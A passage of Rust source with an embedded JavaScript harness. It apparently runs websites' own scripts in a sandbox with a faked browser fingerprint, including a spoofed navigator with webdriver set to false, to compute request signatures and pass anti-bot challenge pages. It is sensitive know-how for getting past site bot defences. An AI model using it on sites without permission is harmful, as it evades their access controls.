const storeOf = (seed, kind) => ({ getItem: (k) => { read(kind + ' ' + String(k), seed[String(k)] !== undefined); return seed[String(k)] === undefined ? null : String(seed[String(k)]); }, setItem: (k, v) => { seed[String(k)] = String(v); }, removeItem: (k) => { delete seed[String(k)]; }, clear: () => { for (const k of Object.keys(seed)) delete seed[k]; }, key: () => null, length: 0 });
const out = { ok: false, value: null, error: '', reads, unanswered };
let g = {
  ctx,
  TextEncoder, TextDecoder, atob, btoa, URL, URLSearchParams,
  console: { log: quiet, warn: quiet, error: quiet, info: quiet, debug: quiet },
  module: { exports: {} },
  exports: {},
};
Object.assign(g, {
  self: g, globalThis: g,
  document: { cookie: '', createElement: create, createElementNS: create, getElementsByTagName: () => [], getElementsByClassName: () => [], querySelector: () => null, querySelectorAll: () => [], addEventListener() {}, removeEventListener() {}, documentElement: el(), head: el(), body: el(), readyState: 'complete' },
  screen: { width: (F.screen && F.screen.width) || 1920, height: (F.screen && F.screen.height) || 1080, availWidth: (F.screen && F.screen.availWidth) || 1920, availHeight: (F.screen && F.screen.availHeight) || 1080, colorDepth: (F.screen && F.screen.colorDepth) || 24, pixelDepth: (F.screen && F.screen.pixelDepth) || 24, orientation: { type: 'landscape-primary' } },
  navigator: {
    userAgent: F.ua || 'Mozilla/5.0', language: F.lang || 'en', languages: F.langs || ['en'], platform: F.platform || 'MacIntel',
    vendor: F.vendor || 'Google Inc.', webdriver: false, cookieEnabled: true, hardwareConcurrency: F.cores || 8, maxTouchPoints: F.touch || 0, plugins: [], mimeTypes: [],
    connection: { effectiveType: '4g', rtt: 50, downlink: 10 },
    userAgentData: (() => { const d = F.uaData || {}; const brands = d.brands || []; const mobile = !!d.mobile; const platform = d.platform || F.platform || 'macOS'; return { brands, mobile, platform, getHighEntropyValues: async () => ({ brands, mobile, platform, architecture: 'x86', bitness: '64', model: '', platformVersion: '15.0.0', uaFullVersion: (F.ua || '').split('Chrome/')[1] || '', fullVersionList: brands }) }; })(),
  },
  location: { href: ctx.url || '', protocol: 'https:', host: ctx.host || '', hostname: ctx.host || '', pathname: ctx.path || '/', search: ctx.search || '', hash: '' },
  innerWidth: 1280, innerHeight: 720, outerWidth: 1280, outerHeight: 800, devicePixelRatio: F.dpr || 2, screenX: 0, screenY: 0,
  chrome: { runtime: {}, loadTimes: quiet, csi: quiet, app: { isInstalled: false } },
  history: { length: 1, state: null, pushState: quiet, replaceState: quiet, back: quiet, forward: quiet, go: quiet },
  localStorage: storeOf(storage.local || {}, 'localStorage'),
  sessionStorage: storeOf(storage.session || {}, 'sessionStorage'),
  Storage: function Storage() {},
  performance: { now: () => Date.now(), timeOrigin: Date.now() },
});
const classes = ['HTMLElement','Element','HTMLCanvasElement','HTMLDivElement','HTMLSpanElement','HTMLIFrameElement','HTMLInputElement','HTMLTextAreaElement','HTMLSelectElement','HTMLFormElement','HTMLScriptElement','HTMLStyleElement','HTMLDivElement','HTMLCollection','NodeList','DocumentFragment','CanvasRenderingContext2D','WebGLRenderingContext','AudioContext','OfflineAudioContext','Image','Document','HTMLDocument','Window','Location','History','MouseEvent','KeyboardEvent','Event','CustomEvent','MutationObserver','IntersectionObserver','ResizeObserver','Storage'];
for (const name of classes) { const f = function () {}; Object.defineProperty(f, 'name', { value: name }); g[name] = f; }
g.document.defaultView = g;
// The clock and randomness are the engine's own and fresh on every run; that the program read them is what a
// reader needs to know of a value that differs from the walk's.
// A request that says when it was made (`ctx.sent_at`) is run at that time; any other at the engine's own.
const sentAt = Number(ctx.sent_at) || 0;
g.Date = new Proxy(Date, {
  construct(target, args) { if (!args.length) { read('the clock', true); return sentAt ? new target(sentAt) : new target(); } return new target(...args); },
  apply(target, _, args) { read('the clock', true); return sentAt ? new target(sentAt).toString() : target(...args); },
  get(target, key) { if (key === 'now') return () => { read('the clock', true); return sentAt || target.now(); }; return target[key]; },
});
g.Math = new Proxy(Math, { get(target, key) { if (key === 'random') return () => { read('randomness', true); return target.random(); }; return target[key]; } });
g.navigator = new Proxy(g.navigator, { get(target, key) { if (typeof key === 'string') read('navigator.' + key, target[key] !== undefined); return target[key]; } });
{
  const doc = g.document;
  for (const find of ['querySelector', 'querySelectorAll', 'getElementById', 'getElementsByName']) {
    const was = doc[find];
    doc[find] = (sel) => { read('document.' + find + ' ' + String(sel).slice(0, 60), false); return typeof was === 'function' ? was(sel) : null; };
  }
  // The page's cookies are the ones the request carried.
  let cookie = Object.entries(ctx.cookies || {}).map(([k, v]) => k + '=' + v).join('; ');
  Object.defineProperty(doc, 'cookie', { get() { read('document.cookie', cookie !== ''); return cookie; }, set(v) { cookie = String(v); }, configurable: true });
}
g.window = g;
try {
  vm.createContext(g);
  // The program's Buffer, crypto, require and named hashes (`md5(text)` and the rest, which a page's own module calls
  // and a program can name directly): its own context's (`installShims`), never the runtime's objects.
  Object.assign(g, installShims(g));
  vm.runInContext(program, g, { filename: 'program.js', timeout: 2000 });
  const expr = "(typeof sign === 'function') ? sign(ctx) : (module.exports && typeof module.exports === 'function' ? module.exports(ctx) : undefined)";
  const v = vm.runInContext(expr, g, { timeout: 2000 });
  if (v && typeof v.then === 'function') throw new Error('sign(ctx) must answer synchronously');
  if (v === undefined || v === null) throw new Error('sign(ctx) answered nothing');
  if (typeof v !== 'string' && typeof v !== 'number') throw new Error('sign(ctx) must answer a string');
  out.ok = true;
  out.value = String(v);
  if (out.value.length > 65536) { out.ok = false; out.error = 'sign(ctx) answered more than 64 KiB'; }
} catch (e) {
  out.ok = false;
  out.error = String((e && e.message) || e).slice(0, 500);
}
process.stdout.write(JSON.stringify(out));
"#;

/// How long a generated program gets to answer one call, in milliseconds.
fn program_budget_ms() -> u64 {
    std::env::var("UNBROWSE_PROGRAM_MS").ok().and_then(|v| v.trim().parse().ok()).unwrap_or(15_000)
}

/// Runs a generated producer on one call's context (`ctx`) and answers the value it returns, or why it didn't.
/// The program is the route's own artifact: it is run as a standalone script in the restricted runtime above, not
/// against a page and not over the signing bridge. A machine without a runtime answers so, and a call that needs
/// the value falls back to the browser.
pub fn run_program(program: &str, ctx: &serde_json::Value, fingerprint: &serde_json::Value, storage: &Storage) -> Result<String, String> {
    let (answer, read) = run_program_read(program, ctx, fingerprint, storage);
    // A program that failed says what it read that nothing here answered: the missing piece, by name.
    answer.map_err(|why| if read.unanswered.is_empty() { why } else { format!("{why}; it read what nothing here answers: {}", read.unanswered.join(", ")) })
}

/// What a program read of the world outside its own arithmetic while it ran: the clock, randomness, cookies,
/// storage, the browser, the document. `unanswered` are the reads the engine had nothing to answer with.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Reads {
    pub read: Vec<String>,
    pub unanswered: Vec<String>,
}

/// `run_program`, with what the program read beside its answer.
pub fn run_program_read(program: &str, ctx: &serde_json::Value, fingerprint: &serde_json::Value, storage: &Storage) -> (Result<String, String>, Reads) {
    let mut read = Reads::default();
    let answer = run_program_in(program, ctx, fingerprint, storage, &mut read);
    (answer, read)
}

fn run_program_in(program: &str, ctx: &serde_json::Value, fingerprint: &serde_json::Value, storage: &Storage, read: &mut Reads) -> Result<String, String> {
    let runtime = runtime().ok_or_else(|| "no signing runtime on this machine".to_string())?;
    let dir = scratch_dir("program").map_err(|e| e.to_string())?;
    let answer = (|| -> Result<String, String> {
        std::fs::write(dir.join("program.js"), program).map_err(|e| e.to_string())?;
        let spec = serde_json::json!({ "ctx": ctx, "fingerprint": fingerprint, "storage": storage });
        std::fs::write(dir.join("spec.json"), spec.to_string()).map_err(|e| e.to_string())?;
        std::fs::write(dir.join("harness.js"), [SHIMS, PROGRAM_HARNESS].concat()).map_err(|e| e.to_string())?;
        let out_path = dir.join("out.json");
        let stdout = std::fs::File::create(&out_path).map_err(|e| e.to_string())?;
        // No page and no line to the node: the program's child reads its own folder and nothing else.
        let mut cmd = contained(&runtime, std::slice::from_ref(&dir)).ok_or_else(|| "the signing runtime on this machine has no permission model to hold a program in".to_string())?;
        if let Some(dom) = dom_module() { cmd.env("UNBROWSE_DOM_MODULE", dom); }
        cmd.arg(dir.join("harness.js"))
            .arg(dir.join("program.js"))
            .arg(dir.join("spec.json"))
            .current_dir(&dir)
            .stdout(Stdio::from(stdout))
            .stdin(Stdio::null())
            .stderr(if std::env::var_os("UNBROWSE_SIGN_DEBUG").is_some() { Stdio::inherit() } else { Stdio::null() });
        let mut child = cmd.spawn().map_err(|e| e.to_string())?;
        // A program that never answers is killed, not waited on: a call can fall back to the browser, but it can't
        // hang on a generated leaf.
        let deadline = std::time::Instant::now() + std::time::Duration::from_millis(program_budget_ms());
        loop {
            match child.try_wait() {
                Ok(Some(_)) => break,
                Ok(None) if std::time::Instant::now() >= deadline => {
                    let _ = child.kill();
                    let _ = child.wait();
                    return Err("the program ran past its time".into());
                }
                Ok(None) => std::thread::sleep(std::time::Duration::from_millis(5)),
                Err(e) => return Err(e.to_string()),
            }
        }
        let said = std::fs::read_to_string(&out_path).map_err(|e| e.to_string())?;
        let said: serde_json::Value = serde_json::from_str(&said).map_err(|e| e.to_string())?;
        if std::env::var_os("UNBROWSE_SIGN_DEBUG").is_some() {
            eprintln!("   [program] {:?}", said);
        }
        let names = |key: &str| said.get(key).and_then(|v| v.as_array()).map(|a| a.iter().filter_map(|x| x.as_str().map(String::from)).collect::<Vec<_>>()).unwrap_or_default();
        *read = Reads { read: names("reads"), unanswered: names("unanswered") };
        if said.get("ok").and_then(|o| o.as_bool()) == Some(true) {
            said.get("value").and_then(|v| v.as_str()).map(String::from).ok_or_else(|| "the program answered no value".into())
        } else {
            Err(said.get("error").and_then(|e| e.as_str()).unwrap_or("the program failed").to_string())
        }
    })();
    let _ = std::fs::remove_dir_all(&dir);
    answer
}

/// The request a page's own code would send: what a signing bridge answers with. Its URL, headers and body are the
/// page's, so a signature computed over its body travels with the request it signs.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Signed {
    pub method: String,
    pub url: String,
    pub headers: Vec<(String, String)>,
    pub body: Option<Vec<u8>>,
    /// The scripts the page's runtime resolved for this signing: the boot set, the chunks it loaded, the modules it
    /// linked. Empty when the runtime is too old to say.
    pub modules: Vec<String>,
    /// The values a generated program answered, one per sample it was given. Empty for a page that signs.
    pub values: Vec<String>,
    /// Which maker made it (`learn.rung`): the page's scripts booted here, or a page the browser kept open.
    pub by: crate::rung::Rung,
}

/// Every request one boot of the page made, and the values a generated program answered (empty for a page that signs).
/// One boot can sign several steps of a route when the page makes them all; the caller keys them by `METHOD path`.
struct Run {
    calls: Vec<Signed>,
    values: Vec<String>,
    /// A page global read after the boot, when the caller asked for one (`read_global`).
    global: Option<String>,
    /// The page's own cookie jar after the boot: what it was sent, and what it wrote (`document.cookie`). A challenge
    /// page earns its clearance here as likely as in a response header.
    cookies: Vec<(String, String)>,
}

/// The request the page's scripts make when booted at `page_url`, read as the answer to `asked`: the call at the same
/// method and path. Its body is the page's own (a signature is bound to it, and the page's ids are in it), so the
/// whole request travels back, not just its headers. None when the runtime is missing or no such call is made.
/// `storage` is what the page had in front of it when it signed (its `localStorage` and `sessionStorage`, carried on
/// the session): a bundle that keeps its key or a nonce there reads it back here.
/// A fetch a page's script makes while it signs, served by the caller: the node answers it with the call's session,
/// its transport and its rule, so the script's network is the client the token is bound to. A sandbox that fetched by
/// itself would leave from another address and without the jar.
pub type Net<'a> = dyn FnMut(&Request) -> Result<crate::trace::Exchange, String> + 'a;

/// The request the page's scripts make when booted at `page_url`, read as the answer to `asked`: the call at the same
/// method and path. Its body is the page's own (a signature is bound to it, and the page's ids are in it), so the
/// whole request travels back, not just its headers. None when the runtime is missing or no such call is made.
/// `storage` is what the page had in front of it when it signed (its `localStorage` and `sessionStorage`, carried on
/// the session): a bundle that keeps its key or a nonce there reads it back here.
#[allow(clippy::too_many_arguments)]
pub fn sign(bundle: &Bundle, page_url: &str, asked: &Request, cookies: &str, storage: &Storage, html: &str, fingerprint: &serde_json::Value, answers: &[crate::signing::Answer], net: Option<&mut Net<'_>>) -> Option<Signed> {
    run(runtime().as_deref(), settle_ms(), bundle, page_url, asked, cookies, storage, html, fingerprint, answers, net, false)
}

/// The same, in a named runtime with the page's scripts given `settle_ms` to boot: the seam tests use it directly so
/// no test has to change the process's environment under another.
#[allow(clippy::too_many_arguments)]
pub fn sign_with(program: Option<&str>, settle_ms: u64, bundle: &Bundle, page_url: &str, asked: &Request, cookies: &str, storage: &Storage, html: &str, fingerprint: &serde_json::Value, net: Option<&mut Net<'_>>) -> Option<Signed> {
    sign_in(program, settle_ms, bundle, page_url, asked, cookies, storage, html, fingerprint, &[], net, false)
}

/// The same with the answers the walk's page read, so a bundle boots on its own data layer without a network: the
/// seam a route's compaction uses to boot a page the way a call would.
#[allow(clippy::too_many_arguments)]
pub(crate) fn sign_in(program: Option<&str>, settle_ms: u64, bundle: &Bundle, page_url: &str, asked: &Request, cookies: &str, storage: &Storage, html: &str, fingerprint: &serde_json::Value, answers: &[crate::signing::Answer], net: Option<&mut Net<'_>>, boot_all: bool) -> Option<Signed> {
    run(program, settle_ms, bundle, page_url, asked, cookies, storage, html, fingerprint, answers, net, boot_all)
}

/// The run itself: the page's scripts (and nothing else) see the state the walk left them, plus the answers the page
/// read, so its data path boots without a network or a rendered page.
#[allow(clippy::too_many_arguments)]
fn run_all(program: Option<&str>, settle_ms: u64, bundle: &Bundle, page_url: &str, cookies: &str, storage: &Storage, html: &str, fingerprint: &serde_json::Value, answers: &[crate::signing::Answer], net: Option<&mut Net<'_>>, boot_all: bool, targets: &[(String, String)], read_global: Option<&str>) -> Option<Run> {
    // A test process runs its sandboxes in parallel threads; each one spawns a node and binds a port. One at a time
    // keeps the suite from racing itself, and a production call is one run anyway.
    #[cfg(test)]
    let _serial = {
        static L: std::sync::Mutex<()> = std::sync::Mutex::new(());
        L.lock().unwrap_or_else(|e| e.into_inner())
    };
    let program = program?;
    static RUNS: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
    let n = RUNS.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let dir = scratch_dir("sign").ok()?;
    let written = (|| -> Option<Run> {
        let spec = serde_json::json!({
            "pageUrl": page_url,
            "cookies": cookies,
            "localStorage": storage.local,
            "sessionStorage": storage.session,
            "html": html,
            "fingerprint": fingerprint,
            "line": net.is_some(),
            "answers": answers,
            "bootAll": boot_all,
            "targets": targets.iter().map(|(m, p)| serde_json::json!({ "method": m, "path": p })).collect::<Vec<_>>(),
            "readGlobal": read_global,
            "settleMs": settle_ms,
            "scriptMs": script_ms().min(settle_ms),
        });
        let scripts: Vec<serde_json::Value> = bundle.iter().map(|(url, body)| serde_json::json!({ "url": url, "body": body })).collect();
        std::fs::write(dir.join("harness.js"), [SHIMS, HARNESS].concat()).ok()?;
        std::fs::write(dir.join("spec.json"), spec.to_string()).ok()?;
        std::fs::write(dir.join("scripts.json"), serde_json::Value::Array(scripts).to_string()).ok()?;
        let out_path = dir.join("out.json");
        let stdout = std::fs::File::create(&out_path).ok()?;
        // The DOM module the child loads, if any: the one resolved here, else the one the environment names.
        let dom = dom_module().or_else(|| std::env::var("UNBROWSE_DOM_MODULE").ok()).filter(|d| d != "shim");
        let mut reads = vec![dir.clone()];
        reads.extend(dom.as_deref().map(dom_reads).unwrap_or_default());
        let mut cmd = contained(program, &reads)?;
        // Node evaluates an ES module chunk only with the flag, and a runtime that got here takes Node's flags
        // (`permits`), whatever it is called.
        cmd.arg("--experimental-vm-modules");
        if let Some(dom) = &dom { cmd.env("UNBROWSE_DOM_MODULE", dom); }
        cmd.arg(dir.join("harness.js"))
            .arg(dir.join("spec.json"))
            .arg(dir.join("scripts.json"))
            .current_dir(&dir)
            .stdout(std::process::Stdio::from(stdout))
            .stderr(if std::env::var_os("UNBROWSE_SIGN_DEBUG").is_some() { std::process::Stdio::inherit() } else { std::process::Stdio::null() })
            // The node's answers to what the page asks of it; a page with no line to the node is told nothing.
            .stdin(if net.is_some() { std::process::Stdio::piped() } else { std::process::Stdio::null() });
        // The unit tests exercise the hand-built shim: a DOM module in the environment (the bank's, a developer's)
        // would change the page they were written against. The child never sees it; the bank's node is its own process.
        #[cfg(test)]
        cmd.env("UNBROWSE_DOM_MODULE", "shim");
        let mut child = cmd.spawn().ok()?;
        let boot_started = std::time::Instant::now();
        // The clock starts when the harness says it is running: a cold or loaded runtime is not the page's silence.
        let spawned = std::time::Instant::now();
        while std::fs::metadata(&out_path).map_or(true, |m| m.len() == 0) && spawned.elapsed() < std::time::Duration::from_secs(20) && child.try_wait().ok().flatten().is_none() {
            std::thread::sleep(std::time::Duration::from_millis(2));
        }
        let ready_ms = spawned.elapsed().as_millis();
        // The page's boot is part of the answer's budget: a page with a hundred chunks takes longer to boot than it
        // takes to settle, and the runtime's own deadline must cover both, or the child is killed mid-boot.
        let deadline = std::time::Instant::now() + std::time::Duration::from_millis(settle_ms + 70_000);
        let said_out = match net {
            Some(fetch) => serve(&mut child, &out_path, fetch, page_url, deadline),
            None => wait_out(&mut child, &out_path, deadline),
        };
        if std::env::var_os("UNBROWSE_SIGN_DEBUG").is_some() {
            eprintln!("   [sign] boot #{} {} ms (ready {} ms, settle {} ms)", n, boot_started.elapsed().as_millis(), ready_ms, settle_ms);
            eprintln!("   [sign] sandbox child output: {:?}", said_out.as_ref().map(String::len));
        }
        let said = said_out?;
        if std::env::var_os("UNBROWSE_SIGN_DEBUG").is_some() {
            let head: String = said.chars().take(240).collect();
            eprintln!("   [sign] sandbox raw {} bytes: {head:?}", said.len());
        }
        // The answer is the last line: the ones before it are the ready mark and what the page asked of the node.
        let said: serde_json::Value = serde_json::from_str(said.rsplit('\n').next().unwrap_or_default()).ok()?;
        if std::env::var_os("UNBROWSE_SIGN_DEBUG").is_some() {
            let all: Vec<String> = said.get("requests").and_then(|r| r.as_array()).into_iter().flatten().map(|r| format!("{} {}", r.get("method").and_then(|m| m.as_str()).unwrap_or("?"), r.get("url").and_then(|u| u.as_str()).unwrap_or("?"))).collect();
            let n_all = all.len();
            let mut calls: Vec<String> = all.iter().take(6).cloned().collect();
            if n_all > 16 { calls.push(format!("… {} more …", n_all - 16)); }
            calls.extend(all.iter().skip(n_all.saturating_sub(10)).cloned());
            eprintln!("   [sign] calls[{}] {:?}", n_all, calls);
            eprintln!("   [sign] sandbox: {} errors {:?}; {} calls {:?}", said.get("errors").and_then(|e| e.as_u64()).unwrap_or(0), said.get("errs"), calls.len(), calls);
            eprintln!("   [sign] lookups {:?}", said.get("lookups"));
        }
        let modules: Vec<String> = said.get("modules").and_then(|m| m.as_array()).map(|a| a.iter().filter_map(|x| x.as_str().map(String::from)).collect()).unwrap_or_default();
        let values: Vec<String> = said.get("values").and_then(|m| m.as_array()).map(|a| a.iter().map(|x| x.as_str().unwrap_or_default().to_string()).collect()).unwrap_or_default();
        // A call the page made with an address of its own (`/api/search`) belongs to the page's origin.
        let base = url::Url::parse(page_url).ok();
        let mut calls = Vec::new();
        for r in said.get("requests")?.as_array()? {
            let raw = r.get("url").and_then(|u| u.as_str()).unwrap_or_default();
            let Some(url) = url::Url::parse(raw).ok().or_else(|| base.as_ref().and_then(|b| b.join(raw).ok())) else { continue };
            let Some(headers) = r.get("headers").and_then(|h| h.as_object()) else { continue };
            calls.push(Signed {
                method: r.get("method").and_then(|m| m.as_str()).unwrap_or("GET").to_uppercase(),
                url: url.to_string(),
                headers: headers.iter().map(|(k, v)| (k.clone(), v.as_str().unwrap_or_default().to_string())).collect(),
                body: r.get("body").and_then(|b| b.as_str()).map(|b| b.as_bytes().to_vec()),
                modules: modules.clone(),
                values: values.clone(),
                by: crate::rung::Rung::Bundle,
            });
        }
        let global = said.get("global").and_then(|g| g.as_str()).map(String::from);
        let cookies = said.get("cookies").and_then(|c| c.as_array()).map(|a| {
            a.iter().filter_map(|p| Some((p.get(0)?.as_str()?.to_string(), p.get(1)?.as_str().unwrap_or_default().to_string()))).collect()
        }).unwrap_or_default();
        Some(Run { calls, values, global, cookies })
    })();
    let _ = std::fs::remove_dir_all(&dir);
    written
}

/// The one call `asked` names, from one boot of the page. The target is that call, so the harness stops shortly after
/// the page makes it instead of waiting out its quiet window.
fn run(program: Option<&str>, settle_ms: u64, bundle: &Bundle, page_url: &str, asked: &Request, cookies: &str, storage: &Storage, html: &str, fingerprint: &serde_json::Value, answers: &[crate::signing::Answer], net: Option<&mut Net<'_>>, boot_all: bool) -> Option<Signed> {
    let targets = vec![(asked.method.to_uppercase(), asked.url.path().to_string())];
    let out = run_all(program, settle_ms, bundle, page_url, cookies, storage, html, fingerprint, answers, net, boot_all, &targets, None)?;
    let made = match out.calls.iter().find(|c| c.method.eq_ignore_ascii_case(&asked.method) && url::Url::parse(&c.url).map(|u| u.path() == asked.url.path()).unwrap_or(false)) {
        Some(made) => made,
        None => { eprintln!("   [sign] no call for {} {}; got {:?}", asked.method, asked.url.path(), out.calls.iter().map(|c| format!("{} {}", c.method, url::Url::parse(&c.url).map(|u| u.path().to_string()).unwrap_or_default())).collect::<Vec<_>>()); return None }
    };
    if std::env::var_os("UNBROWSE_SIGN_DEBUG").is_some() {
        let names: Vec<&str> = made.headers.iter().map(|(k, _)| k.as_str()).collect();
        eprintln!("   [sign] matched {} {} with {} header(s): {:?}", made.method, asked.url.path(), names.len(), names);
    }
    Some(Signed { values: out.values, ..made.clone() })
}

/// One global the page's own code leaves behind, read after the boot: a value the page sets asynchronously (an
/// anti-bot proof, a session token) rather than writing into a request. `scripts` is the producer's own code, not the
/// whole page. None when the global never appears.
#[allow(clippy::too_many_arguments)]
#[allow(dead_code)] // the seam for a page-set value (an async anti-bot proof); measured, not yet a class
pub(crate) fn read_global(name: &str, scripts: &Bundle, page_url: &str, cookies: &str, storage: &Storage, html: &str, fingerprint: &serde_json::Value, answers: &[crate::signing::Answer], net: Option<&mut Net<'_>>) -> Option<String> {
    let program = runtime()?;
    run_all(Some(&program), settle_ms(), scripts, page_url, cookies, storage, html, fingerprint, answers, net, true, &[], Some(name))
        .and_then(|r| r.global)
        .filter(|v| !v.is_empty())
}

/// What one boot of a challenge page produced: every call it made, and the cookie jar it left (the session it was
/// given plus whatever it wrote). A door's clearance is a cookie the site issued in a response or the page wrote; the
/// caller installs it and the site's next answer decides whether it passed.
pub(crate) struct DoorRun {
    // The node acts on the cookies; the calls are the page's own account of what it sent, which the tests read.
    #[cfg_attr(not(test), allow(dead_code))]
    pub calls: Vec<Signed>,
    pub cookies: Vec<(String, String)>,
}

/// Boots a challenge page's own scripts, with the session the walk had and a line to the node for its calls, and
/// returns what it made and what it wrote. Not a route and not a site's data: the page's own proof, run in the
/// page-shaped sandbox so a clearance the page earns is the site's, honestly computed. A page that asks for a
/// person's act (a slider, a captcha) writes nothing here; the agent or the owner meets that door instead.
#[allow(clippy::too_many_arguments)]
pub(crate) fn door_pass(scripts: &Bundle, page_url: &str, cookies: &str, storage: &Storage, html: &str, fingerprint: &serde_json::Value, net: Option<&mut Net<'_>>) -> Option<DoorRun> {
    let program = runtime()?;
    let run = run_all(Some(&program), settle_ms(), scripts, page_url, cookies, storage, html, fingerprint, &[], net, true, &[], None)?;
    Some(DoorRun { calls: run.calls, cookies: run.cookies })
}

/// Every call one boot of the page makes: one boot signs every step of a route whose page makes it, so a call with
/// several signed steps is one page load, not one per step.
#[allow(clippy::too_many_arguments)]
pub(crate) fn sign_page(bundle: &Bundle, page_url: &str, cookies: &str, storage: &Storage, html: &str, fingerprint: &serde_json::Value, answers: &[crate::signing::Answer], net: Option<&mut Net<'_>>, targets: &[(String, String)]) -> Option<Vec<Signed>> {
    let program = runtime()?;
    run_all(Some(&program), settle_ms(), bundle, page_url, cookies, storage, html, fingerprint, answers, net, false, targets, None).map(|r| r.calls)
}

/// The most a page may ask the node for in one run: each ask is a request made with the owner's session, and a page
/// that boots asks for a few dozen things. The asks past this are refused, not sent.
const MOST_ASKS: usize = 256;

/// The most a child's answer may come to, asks and all: far past any page's calls, and short of a file that fills the
/// disk or the node's memory. A child that writes more is stopped and nothing of its answer is read.
const MOST_SAID: u64 = 64 * 1024 * 1024;

/// Stops a child and takes it in.
fn stop(child: &mut std::process::Child) {
    let _ = child.kill();
    let _ = child.wait();
}

/// A child's whole answer, unless it came to more than one may (`MOST_SAID`).
fn said(out: &std::path::Path) -> Option<String> {
    if std::fs::metadata(out).ok()?.len() > MOST_SAID {
        return None;
    }
    std::fs::read_to_string(out).ok()
}

/// Runs the child, answering what the page asks of the node, until it exits or `deadline` passes. An ask is a line
/// the child writes to its answer (`out`, read here as it grows) and the reply a line on its stdin: the line is the
/// child's own two ends, which nothing else on the machine can write to or read, so it carries no token and the child
/// needs no network for it. The deadline, the child's end and the run's share of asks (`MOST_ASKS`) hold between one
/// ask and the next, not only between one look at the answer and the next.
fn serve(child: &mut std::process::Child, out: &std::path::Path, net: &mut Net<'_>, page: &str, deadline: std::time::Instant) -> Option<String> {
    use std::io::{Read, Write};
    // Replies are written on a thread of their own: a child that isn't reading (a script in a long loop, a reply
    // bigger than the pipe holds) must not keep the node past the deadline. It ends when the child's stdin does.
    let (replies, to_child) = std::sync::mpsc::channel::<String>();
    let mut stdin = child.stdin.take()?;
    std::thread::spawn(move || {
        for reply in to_child {
            if stdin.write_all(reply.as_bytes()).and_then(|_| stdin.write_all(b"\n")).is_err() {
                break;
            }
        }
    });
    let mut written = std::fs::File::open(out).ok()?;
    let mut unread: Vec<u8> = Vec::new();
    let (mut read, mut asks) = (0u64, 0usize);
    loop {
        // What the child wrote since the last look, and never more than an answer may still come to.
        read += (&mut written).take((MOST_SAID + 1).saturating_sub(read)).read_to_end(&mut unread).unwrap_or(0) as u64;
        if read > MOST_SAID {
            stop(child);
            return None;
        }
        // Each whole line that is an ask is answered, while the run still has time and the child is still there.
        while let Some(end) = unread.iter().position(|b| *b == b'\n') {
            if std::time::Instant::now() >= deadline || !matches!(child.try_wait(), Ok(None)) {
                break;
            }
            let line: Vec<u8> = unread.drain(..=end).collect();
            if let Some(reply) = answer(&String::from_utf8_lossy(&line), page, &mut asks, net) {
                let _ = replies.send(reply);
            }
        }
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) if std::time::Instant::now() < deadline => std::thread::sleep(std::time::Duration::from_millis(10)),
            _ => {
                stop(child);
                break;
            }
        }
    }
    said(out)
}

/// Runs the child to its end, or kills it at `deadline`, or when its answer comes to more than one may.
fn wait_out(child: &mut std::process::Child, out: &std::path::Path, deadline: std::time::Instant) -> Option<String> {
    loop {
        if std::fs::metadata(out).is_ok_and(|m| m.len() > MOST_SAID) {
            stop(child);
            return None;
        }
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) if std::time::Instant::now() < deadline => std::thread::sleep(std::time::Duration::from_millis(20)),
            _ => {
                stop(child);
                break;
            }
        }
    }
    said(out)
}

/// Whether `to` is on the page's own site: the only place a page's line to the node reaches. A page with a public
/// name has its registrable domain. A page with none (this machine, an address, a name on the owner's network) has
/// its own origin and nothing else: another port there is another service, and none of the page's.
fn on_the_pages_site(to: &url::Url, page: &url::Url) -> bool {
    match page.host_str() {
        Some(host) if crate::identity::is_public_name(host) => to.host_str().is_some_and(|h| crate::identity::same_site(h, host)),
        Some(_) => to.origin() == page.origin(),
        None => false,
    }
}

/// One fetch from the page: the caller makes it, and this is the reply for the sandbox, with the ask's number. None
/// for a line that is no ask (the ready mark, the answer itself). An ask that names no address gets nothing, and so
/// does one past the run's share (`asks`, `MOST_ASKS`) and one for anywhere but the page's own site
/// (`on_the_pages_site`), whoever's route it is: the line carries the node's session and its place on the network,
/// and a page's code is not given those for anywhere else. Refused here, before the caller's transport hears of it.
/// A redirect is not followed, wherever it leads: the caller asks its transport for the one address
/// (`Fetch::fetch_unredirected`), and an answer that is a redirect, or that a transport brought back from another
/// site all the same, is not the page's to read.
fn answer(line: &str, page: &str, asks: &mut usize, net: &mut Net<'_>) -> Option<String> {
    let v = serde_json::from_str::<serde_json::Value>(line.trim()).ok()?;
    let id = v.get("ask")?.as_u64()?;
    let refused = |why: &str| Some(serde_json::json!({ "id": id, "status": 0, "headers": [], "body": "", "error": why }).to_string());
    *asks += 1;
    if *asks > MOST_ASKS {
        return refused("the page has asked the node for all it may in one run");
    }
    let Some(url) = v.get("url").and_then(|u| u.as_str()).and_then(|u| url::Url::parse(u).ok()) else { return refused("the page asked for no address") };
    let page = url::Url::parse(page).ok();
    let own = |to: &url::Url| page.as_ref().is_some_and(|page| on_the_pages_site(to, page));
    if !own(&url) {
        if std::env::var_os("UNBROWSE_SIGN_DEBUG").is_some() {
            eprintln!("   [sign] the page asked {url}, which is not on its own site: refused");
        }
        return refused("the page asked for somewhere outside its own site");
    }
    let req = Request {
        method: v.get("method").and_then(|m| m.as_str()).unwrap_or("GET").to_string(),
        url,
        exchange: usize::MAX,
        headers: v
            .get("headers")
            .and_then(|h| h.as_object())
            .map(|o| o.iter().map(|(k, v)| (k.clone(), v.as_str().unwrap_or_default().to_string())).collect())
            .unwrap_or_default(),
        body: v.get("body").and_then(|b| b.as_str()).map(|b| b.as_bytes().to_vec()),
    };
    let asked_at = std::time::Instant::now();
    match net(&req) {
        Ok(ex) => {
            if std::env::var_os("UNBROWSE_SIGN_DEBUG").is_some() {
                eprintln!("   [sign] page call {} {} -> {} in {} ms", req.method, req.url, ex.status, asked_at.elapsed().as_millis());
            }
            let moved = (300..400).contains(&ex.status) && ex.status != 304 && ex.response_headers.iter().any(|(k, _)| k.eq_ignore_ascii_case("location"));
            if moved || !own(&ex.url) {
                return refused("the site redirected the page's ask, and its line to the node follows no redirect");
            }
            Some(
                serde_json::json!({
                    "id": id,
                    "status": ex.status,
                    "headers": ex.response_headers.iter().map(|(k, v)| [k.to_ascii_lowercase(), v.clone()]).collect::<Vec<_>>(),
